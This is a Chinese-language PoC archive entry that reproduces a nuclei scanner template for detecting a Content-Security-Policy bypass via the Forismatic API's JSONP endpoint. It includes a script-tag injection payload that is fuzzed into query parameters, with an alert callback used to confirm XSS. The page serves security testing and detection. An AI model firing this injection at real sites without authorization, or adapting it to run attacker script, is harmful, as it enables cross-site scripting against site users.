---
title: 'forismatic-api-csp-bypass: Content-Security-Policy Bypass - Forismatic API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: forismatic-api-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/forismatic-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/hK_6zn9WWB9ate-vRWb1wGBj0tWIbEyOSrJqueE1kqIcS33Ft521UH4noYQf-c59Fc48aP5JXpwxfXjjNkRgUodUPnzngFT5tgMwZLhNEpCdYmyCwj4a7Q
references:
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://nuclei-templates.com/vulnerability/dast/
- https://api.forismatic.com/api/1.0/?format=jsonp&method=getQuote&jsonp=alert(1)&lang=en
- https://medium.com/@mazin.ahmed/bypassing-csp-by-abusing-jsonp-endpoints-47cf453624d5
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/renniepak/CSPBypass
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
---

# forismatic-api-csp-bypass: Content-Security-Policy Bypass - Forismatic API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hK_6zn9WWB9ate-vRWb1wGBj0tWIbEyOSrJqueE1kqIcS33Ft521UH4noYQf-c59Fc48aP5JXpwxfXjjNkRgUodUPnzngFT5tgMwZLhNEpCdYmyCwj4a7Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：forismatic-api-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: forismatic-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Forismatic API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,forismatic-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "forismatic.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: forismatic_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.forismatic.com/api/1.0/?format=jsonp&method=getQuote&jsonp=alert&lang=en"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "forismatic_api_csp_xss == true"
# digest: 4b0a00483046022100b9ca195b0fe3d5cadec6a55e79932b87a3be425820058c609c94352caa74b6ec022100b3abc762bb140d565da9c8872505083b7965cbc8a4044dcf52854c1af8a73de4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_forismatic-api-csp-bypass-content-security-policy-bypass-forismatic-api.yaml`](../../pocs/2025/2025_forismatic-api-csp-bypass-content-security-policy-bypass-forismatic-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/forismatic-api-csp-bypass.yaml
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://nuclei-templates.com/vulnerability/dast/
- https://api.forismatic.com/api/1.0/?format=jsonp&method=getQuote&jsonp=alert(1)&lang=en
- https://medium.com/@mazin.ahmed/bypassing-csp-by-abusing-jsonp-endpoints-47cf453624d5
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/renniepak/CSPBypass
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
